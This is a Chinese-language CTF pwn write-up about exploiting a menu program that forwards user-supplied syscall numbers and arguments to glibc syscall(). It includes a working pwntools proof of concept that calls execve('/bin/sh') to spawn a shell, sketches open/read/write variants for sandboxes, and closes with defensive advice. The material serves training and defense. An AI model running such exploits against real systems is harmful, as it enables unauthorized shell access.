---
id: ctf-pwn-syscall-menu-arbitrary-syscall-execve
title: 菜单式任意 syscall 调用：用程序自带的调用号/参数选择功能直接 execve("/bin/sh",0,0) 拿 shell
type: scenario
domain: ctf
path: ctf/pwn
technique: menu-arbitrary-syscall-execve
tags:
- ctf
- pwn
- syscall
- execve
- feature-abuse
- no-memory-corruption
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1145
  verified_at: '2026-12-13T10:40:26+08:00'
  notes: 已对照原文全文与20张图片核对 菜单选项1回显缓冲区地址与选项3按输入调用号参数个数参数值透传syscall的机制及execve利用链一致 全保护场景描述无误 无来源泄漏字段
url: /docs/ctf/pwn/ctf-pwn-syscall-menu-arbitrary-syscall-execve/
draft: false
kb_aliases:
- 任意 syscall 菜单
- syscall playground
- 程序自带 syscall 功能 execve
- scanf 读入系统调用号
- glibc syscall wrapper 透传
---

## 一句话结论

当题目的菜单同时提供「准备缓冲区并回显其地址」与「按用户输入的调用号、参数个数和参数值调用 glibc `syscall()` wrapper」两项功能时，不需要任何内存破坏：先用前者写入 `/bin/sh\x00` 并把回显地址记下来，再用后者传 `59`、缓冲区地址、`0`、`0`，程序自己执行的 `syscall(59, buf, 0, 0)` 就是 `execve("/bin/sh", NULL, NULL)`；Full RELRO、Canary、NX、PIE 全开也拦不住，因为这些保护只针对内存破坏路径。

## 原理

- **syscall wrapper 语义**：glibc 的 `syscall(number, arg1, ..., arg6)` 不做任何校验，直接把调用号放进 `rax`、参数按序放进 `rdi/rsi/rdx/r10/r8/r9` 后执行 `syscall` 指令。x86-64 下 `59` 即 `execve`，参数依次为路径指针、argv、envp。
- **调用号与参数完全来自用户输入**：题目用 `scanf("%d")` 读“要调用哪个 syscall”，用 `scanf("%llu")` 逐个读参数值，再 `syscall(v4, s, v10, ..., v14)` 透传。这等于把任意系统调用能力开放给了会话方，没有白名单、没有入口限制。
- **地址回显解决 ASLR 问题**：选项 1 把用户数据写入一个堆/静态缓冲区并打印其地址，正好提供了 `execve` 第一个参数（`"/bin/sh"` 字符串指针）在运行时的真实地址；PIE/ASLR 因而不构成障碍。
- **为什么全保护仍然有效绕过**：利用路径不触碰返回地址、GOT、堆元数据，checksec 中的 RELRO/Canary/NX/PIE 全部无关；唯一“漏洞”是功能设计本身。
- **同类思路**：任意系统调用入口也可用来做 `open/read/write`（若沙箱禁 `execve`）、`mprotect` 改页权限后再执行注入代码等。

## 触发条件

- 二进制提供用户可控的系统调用接口：调用号、参数个数、参数值至少有一项来自输入，且直接传给 `syscall()`/`syscall` 指令。
- 程序能提供一个可写且地址可获知（回显或固定地址）的缓冲区用于存放 `"/bin/sh"`。
- 无 seccomp 过滤 `execve`（若过滤，改用同一接口发 `open/read/write` 或 `openat/sendfile` 读 flag）。
- 会话具备继续交互的 stdin/stdout。

## 利用步骤

1. 逆向菜单，确认选项 3 把 `scanf` 读入的整数直接作为系统调用号，参数个数和值也来自输入，最终调用 `syscall(号, 参数表)`。
2. 选选项 1（准备缓冲区），发送 `b"/bin/sh\x00"`，从回显中解析运行时地址 `buf_addr`。
3. 选选项 3（发起系统调用），依次发送：系统调用号 `59`、参数个数 `3`、参数 `buf_addr`、`0`、`0`。
4. 程序执行 `execve("/bin/sh", NULL, NULL)`，会话变成 shell；后续照常交互即可。

## PoC

```python
from pwn import *
context(arch='amd64', os='linux')
p = process('./pwn')          # 或 remote(host, port)

def menu(ch):
    p.sendlineafter(b'Your choice: ', str(ch).encode())

# 选项 1：准备缓冲区，回显地址
menu(1)
p.recvuntil(b'located at ')
buf = int(p.recvline().strip(), 16)
p.sendafter(b'data: ', b'/bin/sh\x00')

# 选项 3：syscall(59, buf, 0, 0) == execve("/bin/sh", NULL, NULL)
menu(3)
p.sendlineafter(b'call: ', b'59')
p.sendlineafter(b'count:', b'3')
for arg in (buf, 0, 0):
    p.sendlineafter(b'argument', str(arg).encode())

p.interactive()
```

## 变体与关联

- **沙箱变体**：存在 seccomp 且禁 `execve` 时，同一接口改发 `open/openat + read + write` 的 ORW 链，读取 flag 后写回 stdout。
- **参数不自由的变体**：参数表固定在全局内存时，需要先通过溢出/任意写填参数表再触发 stub，见 [[binary-pwn-stack-return-check-global-syscall-args-execve]]。
- **VM/解释器变体**：自定义 VM 的 syscall 指令若调用号可控，同样可直接 `execve`，见 [[ctf-pwn-vm-syscall-opcode-stack-leak-61byte-orw]]。
- **边界**：若接口对调用号做白名单（只允许 read/write 等）、或用 `seccomp` 禁用高危系统调用，该路径失效；若缓冲区地址不回显但位于固定地址（非 PIE 的 .bss），仍可直接引用。

## 检测与防御

- **出题/开发侧**：不要把用户输入直接作为系统调用号或参数传给 `syscall()`；如确需使用，采用枚举白名单并将参数值钳制在安全范围，且配合 seccomp 限制可调用集合。
- **检测（蓝队）**：监控进程在短时间内由同一会话触发 `execve` 且 argv 指向用户可控缓冲区的行为；对“菜单式 syscall 调度”类接口做代码审计标记。
- **比赛视角**：checksec 全绿不代表安全，先看功能是否直接暴露危险原语，再考虑内存破坏利用。
